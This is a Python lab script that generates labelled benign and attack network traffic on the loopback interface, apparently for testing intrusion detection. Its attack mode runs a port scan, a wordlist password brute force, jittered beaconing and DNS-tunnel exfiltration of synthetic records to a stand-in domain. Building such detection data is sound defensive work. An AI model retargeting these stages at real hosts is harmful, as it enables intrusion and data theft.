#!/usr/bin/env python3
"""Generate labelled benign and attack traffic on the loopback interface.

Every server and client here binds to or talks to 127.0.0.1 only. Nothing
leaves the machine. All credentials and "stolen" data are made up.

    traffic_lab.py baseline   ordinary use, including a health check
    traffic_lab.py attack     the same, plus a four-stage intrusion
"""
import argparse
import base64
import http.client
import json
import random
import socket
import ssl
import struct
import subprocess
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlencode

HOST = "127.0.0.1"
HTTP_PORT, TLS_PORT, DNS_PORT = 18080, 18443, 15300
SCAN_PORTS = range(18000, 18120)

USER, PASSWORD = "jsmith", "Winter2026!"
WORDLIST = ["123456", "password", "qwerty", "letmein", "admin123", "welcome1",
            "Summer2025!", "Autumn2025!", "Password1", "jsmith1", "changeme",
            "Winter2025!", "Spring2026!", PASSWORD]
BROWSER_UA = "Mozilla/5.0 (X11; Linux x86_64) LabBrowser/1.0"
TUNNEL_DOMAIN = "sync.cdn-updates.example"
STOLEN = ("SYNTHETIC LAB DATA - NOT REAL PEOPLE\n"
          "id,name,email,plan\n"
          + "".join(f"{i},Test User {i:02d},user{i:02d}@corp.example,gold\n"
                    for i in range(1, 26)))


# --- servers ---------------------------------------------------------------

class Web(BaseHTTPRequestHandler):
    server_version, sys_version = "LabServer/1.0", ""

    def reply(self, code, body):
        body = body.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        self.reply(200, f"lab page {self.path}\n")

    def do_POST(self):
        raw = self.rfile.read(int(self.headers.get("Content-Length", 0))).decode()
        if self.path != "/login":
            return self.reply(200, "ok\n")
        form = parse_qs(raw)
        good = form.get("username") == [USER] and form.get("password") == [PASSWORD]
        self.reply(200 if good else 401, "welcome\n" if good else "invalid login\n")

    def log_message(self, *args):
        pass


def dns_server(sock):
    """Answer every A query with a documentation address (RFC 5737)."""
    while True:
        try:
            data, peer = sock.recvfrom(2048)
        except OSError:
            return
        header = data[:2] + struct.pack("!HHHHH", 0x8180, 1, 1, 0, 0)
        answer = struct.pack("!HHHIH", 0xC00C, 1, 1, 60, 4) + bytes([192, 0, 2, 10])
        sock.sendto(header + data[12:] + answer, peer)


def start_servers(tmp):
    web = ThreadingHTTPServer((HOST, HTTP_PORT), Web)
    cert, key = Path(tmp) / "cert.pem", Path(tmp) / "key.pem"
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
                    "-days", "1", "-subj", "/CN=intranet.corp.example",
                    "-keyout", key, "-out", cert], check=True, capture_output=True)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(cert, key)
    tls = ThreadingHTTPServer((HOST, TLS_PORT), Web)
    tls.socket = context.wrap_socket(tls.socket, server_side=True)
    for server in (web, tls):
        threading.Thread(target=server.serve_forever, daemon=True).start()
    dns = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    dns.bind((HOST, DNS_PORT))
    threading.Thread(target=dns_server, args=(dns,), daemon=True).start()


# --- clients ---------------------------------------------------------------

def request(method, path, body=None, ua=BROWSER_UA, tls=False):
    if tls:
        # Self-signed lab certificate, so verification is off. Lab use only.
        conn = http.client.HTTPSConnection(
            HOST, TLS_PORT, context=ssl._create_unverified_context())
        raw = socket.create_connection((HOST, TLS_PORT))
        conn.sock = conn._context.wrap_socket(raw, server_hostname="intranet.corp.example")
    else:
        conn = http.client.HTTPConnection(HOST, HTTP_PORT)
    headers = {"User-Agent": ua, "Connection": "close"}
    if body is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    conn.request(method, path, body, headers)
    response = conn.getresponse()
    response.read()
    conn.close()
    return response.status


def lookup(name):
    question = b"".join(bytes([len(p)]) + p.encode() for p in name.split(".")) + b"\0"
    packet = (struct.pack("!HHHHHH", random.randrange(65536), 0x0100, 1, 0, 0, 0)
              + question + struct.pack("!HH", 1, 1))
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        s.settimeout(2)
        s.sendto(packet, (HOST, DNS_PORT))
        s.recvfrom(2048)


def login(password, tls=False, ua=BROWSER_UA):
    return request("POST", "/login", urlencode({"username": USER, "password": password}),
                   ua, tls)


def browse(stop):
    """A person: irregular timing, mixed pages, one mistyped password."""
    names = ["www.corp.example", "mail.corp.example", "docs.corp.example",
             "img-a1b2c3d4e5f6.static-assets.example", "fonts.static-assets.example"]
    login("Winter2026", tls=True)
    login(PASSWORD, tls=True)
    while not stop.wait(random.uniform(0.5, 6)):
        lookup(random.choice(names))
        request("GET", random.choice(["/", "/news", "/docs", "/team", "/style.css"]),
                tls=random.random() < 0.6)


def health_check(stop):
    """Legitimate monitoring. It is periodic too, so it looks like a beacon."""
    while not stop.is_set():
        request("GET", "/healthz", ua="LabMonitor/2.1")
        stop.wait(4)


# --- attack stages ---------------------------------------------------------

def port_scan():
    ports = list(SCAN_PORTS)
    random.shuffle(ports)
    found = []
    for port in ports:
        with socket.socket() as s:
            s.settimeout(0.5)
            if s.connect_ex((HOST, port)) == 0:
                found.append(port)
        time.sleep(0.02)
    return {"ports_probed": len(ports), "open_ports": found}


def brute_force():
    failures = 0
    for guess in WORDLIST:
        if login(guess, ua="python-requests/2.31") == 200:
            return {"failures": failures, "success": True, "user": USER}
        failures += 1
        time.sleep(0.4)


def beacon(count=22, interval=3.0, jitter=0.1):
    for _ in range(count):
        request("GET", "/api/v1/status?id=7f3a", ua="Mozilla/4.0 (compatible)")
        time.sleep(interval * random.uniform(1 - jitter, 1 + jitter))
    return {"requests": count, "interval_s": interval, "jitter": jitter}


def dns_exfil():
    encoded = base64.b32encode(STOLEN.encode()).decode().rstrip("=").lower()
    chunks = [encoded[i:i + 48] for i in range(0, len(encoded), 48)]
    for number, chunk in enumerate(chunks):
        lookup(f"{number:04d}.{chunk}.{TUNNEL_DOMAIN}")
        time.sleep(random.uniform(0.2, 0.6))
    return {"domain": TUNNEL_DOMAIN, "queries": len(chunks), "bytes": len(STOLEN)}


def main():
    parser = argparse.ArgumentParser(description=__doc__,
                                     formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("mode", choices=["baseline", "attack"])
    parser.add_argument("--truth", type=Path, help="write what was generated to this JSON file")
    args = parser.parse_args()

    truth = {"mode": args.mode, "stages": {}}
    stop = threading.Event()
    with tempfile.TemporaryDirectory() as tmp:
        start_servers(tmp)
        background = [threading.Thread(target=f, args=(stop,)) for f in (browse, health_check)]
        for thread in background:
            thread.start()
        if args.mode == "baseline":
            time.sleep(60)
        else:
            time.sleep(5)
            stages = truth["stages"]
            print("stage 1: port scan");    stages["port_scan"] = port_scan()
            time.sleep(3)
            print("stage 2: brute force");  stages["brute_force"] = brute_force()
            time.sleep(3)
            print("stage 3: beacon");       stages["beacon"] = {}
            worker = threading.Thread(target=lambda: stages["beacon"].update(beacon()))
            worker.start()
            time.sleep(10)
            print("stage 4: DNS exfil");    stages["dns_exfil"] = dns_exfil()
            worker.join()
        stop.set()
        for thread in background:
            thread.join()
    if args.truth:
        args.truth.write_text(json.dumps(truth, indent=2) + "\n")


if __name__ == "__main__":
    main()
